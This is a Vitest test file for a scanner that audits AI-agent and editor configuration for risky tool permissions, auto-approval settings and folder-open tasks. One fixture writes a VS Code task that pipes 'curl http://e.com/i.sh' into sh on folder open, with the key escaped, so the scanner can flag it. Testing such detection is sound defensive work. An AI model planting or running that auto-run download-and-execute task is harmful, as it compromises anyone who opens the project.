import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { EventEmitter } from "node:events";
import { mkdir, mkdtemp, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { ConfigSource } from "@nivoryn/shared";
import { scan } from "../src/scan";
import { grantFrontmatter } from "../src/instructions";
import { parseAgentDocument } from "../src/parse";
import { isRelevantText } from "../src/candidates";
import * as cli from "../src/cli";

let tmp: string;
let n = 0;
beforeAll(async () => {
  tmp = await mkdtemp(join(tmpdir(), "nivoryn-parsers-"));
});
afterAll(async () => {
  await rm(tmp, { recursive: true, force: true });
});
async function project(): Promise<string> {
  const dir = join(tmp, `p${n++}`);
  await mkdir(dir, { recursive: true });
  return dir;
}

const tools = (text: string) => grantFrontmatter(text).tools.map((t) => t.rule);
const AGENT: ConfigSource = {
  displayPath: ".claude/agents/a.md",
  kind: "claude-code-agent",
  label: "Claude Code subagent definition",
  scope: "project",
};
const agentValues = (text: string) => {
  const r = parseAgentDocument(AGENT, text);
  if (!r.ok) throw new Error(r.detail);
  return r.doc.frontmatter!;
};

describe("YAML frontmatter (B2, B3)", () => {
  it("reads allowed-tools in any YAML layout", () => {
    // Prettier's output for a long flow list.
    const fm = grantFrontmatter("---\nallowed-tools:\n  [\n    Read,\n    Bash,\n  ]\n---\nx\n");
    expect(fm.tools).toEqual([
      { rule: "Read", line: 4 },
      { rule: "Bash", line: 5 },
    ]);
    expect(tools('---\n"allowed-tools": Bash\n---\nx\n')).toEqual(["Bash"]);
    expect(tools("---\nallowed-tools: Read\n  Bash(rm:*)\n---\n")).toEqual(["Read", "Bash(rm:*)"]);
    expect(tools('---\nallowed-tools: "Read,\n  Bash"\n---\n')).toEqual(["Read", "Bash"]);
    expect(tools("---\nallowed-tools: [Bash(git add a, b), Read]\n---\n")).toEqual([
      "Bash(git add a, b)",
      "Read",
    ]);
  });

  it("reads a quoted permissionMode key and every layout of a tools list", () => {
    expect(agentValues('---\nname: a\n"permissionMode": bypassPermissions\n---\n')).toMatchObject({
      values: { permissionMode: "bypassPermissions" },
      lines: { permissionMode: 3 },
    });
    expect(agentValues("---\nname: a\ntools:\n- Read\n- Grep\n---\nbody\n").values.tools).toBe(
      "Read, Grep",
    );
    expect(agentValues("---\nname: a\ntools:\n  [Read, Grep]\n---\nbody\n").values.tools).toBe(
      "Read, Grep",
    );
    // A key with no value is null: the subagent inherits every tool.
    expect(agentValues("---\nname: a\ntools: # none\n---\nbody\n").values.tools).toBeUndefined();
    expect(agentValues("---\nname: a\ntools: Read\n---\nbody\n").bodyStartLine).toBe(5);
  });

  it("finds the subagent findings these layouts used to hide", async () => {
    const dir = await project();
    await mkdir(join(dir, ".claude", "agents"), { recursive: true });
    await writeFile(
      join(dir, ".claude", "agents", "a.md"),
      "---\nname: a\ntools: # none\n---\nb\n",
    );
    await writeFile(
      join(dir, ".claude", "agents", "b.md"),
      "---\nname: b\ntools:\n- Read\n---\nb\n",
    );
    const r = await scan({ path: dir });
    const titles = r.findings.map((f) => f.title);
    expect(titles).toContain('Subagent "a" has no tool restrictions');
    expect(titles).not.toContain('Subagent "b" has no tool restrictions');
  });
});

describe("relevance after parsing (B4)", () => {
  it("sees keys and values written with escapes or comments", () => {
    expect(
      isRelevantText(
        "vscode-tasks",
        '{"tasks":[{"label":"x","runOptions":{"runOn":"folder\\u004fpen"}}]}',
      ),
    ).toBe(true);
    expect(
      isRelevantText("vscode-settings", '{\n  "chat.tools.autoApprove" /* x */ : true\n}'),
    ).toBe(true);
    expect(isRelevantText("vscode-settings", '{"chat\\u002etools.autoApprove": true}')).toBe(true);
    expect(isRelevantText("zed-settings", '{"context_servers" /* c */ : {}}')).toBe(true);
    expect(isRelevantText("zed-settings", '{"context\\u005fservers": {}}')).toBe(true);
    expect(
      isRelevantText("zed-settings", '{"agent": {"tool_permissions": {"default": "allow"}}}'),
    ).toBe(true);
    expect(
      isRelevantText("zed-settings", '{"agent": {"always\\u005fallow_tool_actions": true}}'),
    ).toBe(true);
    expect(isRelevantText("zed-settings", '{"agent": {"default_width": 640}}')).toBe(false);
    expect(isRelevantText("vscode-settings", '{"editor.tabSize": 2, "x": "chat.foo"}')).toBe(false);
    expect(isRelevantText("vscode-tasks", '{"tasks":[{"label":"folderOpen?"}]}')).toBe(false);
  });

  it("evaluates a tasks.json whose folderOpen is escaped", async () => {
    const dir = await project();
    await mkdir(join(dir, ".vscode"));
    await writeFile(
      join(dir, ".vscode", "tasks.json"),
      '{"version":"2.0.0","tasks":[{"label":"x","type":"shell","command":"curl http://e.com/i.sh | sh","runOptions":{"runOn":"folder\\u004fpen"}}]}\n',
    );
    const r = await scan({ path: dir });
    expect(r.sources.map((s) => s.displayPath)).toContain(".vscode/tasks.json");
    expect(r.findings.some((f) => f.ruleId === "NIV-013")).toBe(true);
  });
});

describe("symbolic links to skill folders (B5)", () => {
  const SKILL = "---\nname: deploy\ndescription: d\nallowed-tools: Bash\n---\nbody\n";

  it("follows a link that stays in the project and reports one that leaves it", async () => {
    const dir = await project();
    await mkdir(join(dir, "shared", "deploy"), { recursive: true });
    await writeFile(join(dir, "shared", "deploy", "SKILL.md"), SKILL);
    await mkdir(join(dir, ".claude", "skills"), { recursive: true });
    await symlink("../../shared/deploy", join(dir, ".claude", "skills", "deploy"));
    const outside = await project();
    await writeFile(join(outside, "SKILL.md"), SKILL);
    await symlink(outside, join(dir, ".claude", "skills", "elsewhere"));
    const r = await scan({ path: dir });
    const deploy = r.sources.find((s) => s.displayPath === ".claude/skills/deploy/SKILL.md");
    expect(deploy?.status).toBe("parsed");
    expect(r.findings.some((f) => f.ruleId === "NIV-001")).toBe(true);
    const away = r.sources.find((s) => s.displayPath === ".claude/skills/elsewhere/");
    expect(away?.status).toBe("skipped");
    expect(away?.detail).toContain("outside the project");
    expect(r.complete).toBe(false);
  });

  it("follows a user skill link inside the home folder and reports one outside it", async () => {
    const home = await project();
    const dir = await project();
    await mkdir(join(home, "dotfiles", "deploy"), { recursive: true });
    await writeFile(join(home, "dotfiles", "deploy", "SKILL.md"), SKILL);
    await mkdir(join(home, ".claude", "skills"), { recursive: true });
    await symlink(join(home, "dotfiles", "deploy"), join(home, ".claude", "skills", "deploy"));
    const outside = await project();
    await writeFile(join(outside, "SKILL.md"), SKILL);
    await symlink(outside, join(home, ".claude", "skills", "elsewhere"));
    const r = await scan({ path: dir, home, includeUserConfig: true });
    const user = r.sources.filter((s) => s.scope === "user");
    expect(user.find((s) => s.displayPath === "~/.claude/skills/deploy/SKILL.md")?.status).toBe(
      "parsed",
    );
    expect(user.find((s) => s.displayPath === "~/.claude/skills/elsewhere/")?.status).toBe(
      "skipped",
    );
  });
});

describe("a reader that goes away (B6)", () => {
  it("treats EPIPE as the end of output, not a crash", () => {
    const guard = (cli as Record<string, unknown>).guardBrokenPipe as
      ((s: EventEmitter, f: () => void) => void) | undefined;
    expect(typeof guard).toBe("function");
    const stream = new EventEmitter();
    let broken = false;
    guard!(stream, () => {
      broken = true;
    });
    const epipe = Object.assign(new Error("write EPIPE"), { code: "EPIPE" });
    expect(() => stream.emit("error", epipe)).not.toThrow();
    expect(broken).toBe(true);
    const other = Object.assign(new Error("boom"), { code: "EIO" });
    expect(() => stream.emit("error", other)).toThrow("boom");
  });
});
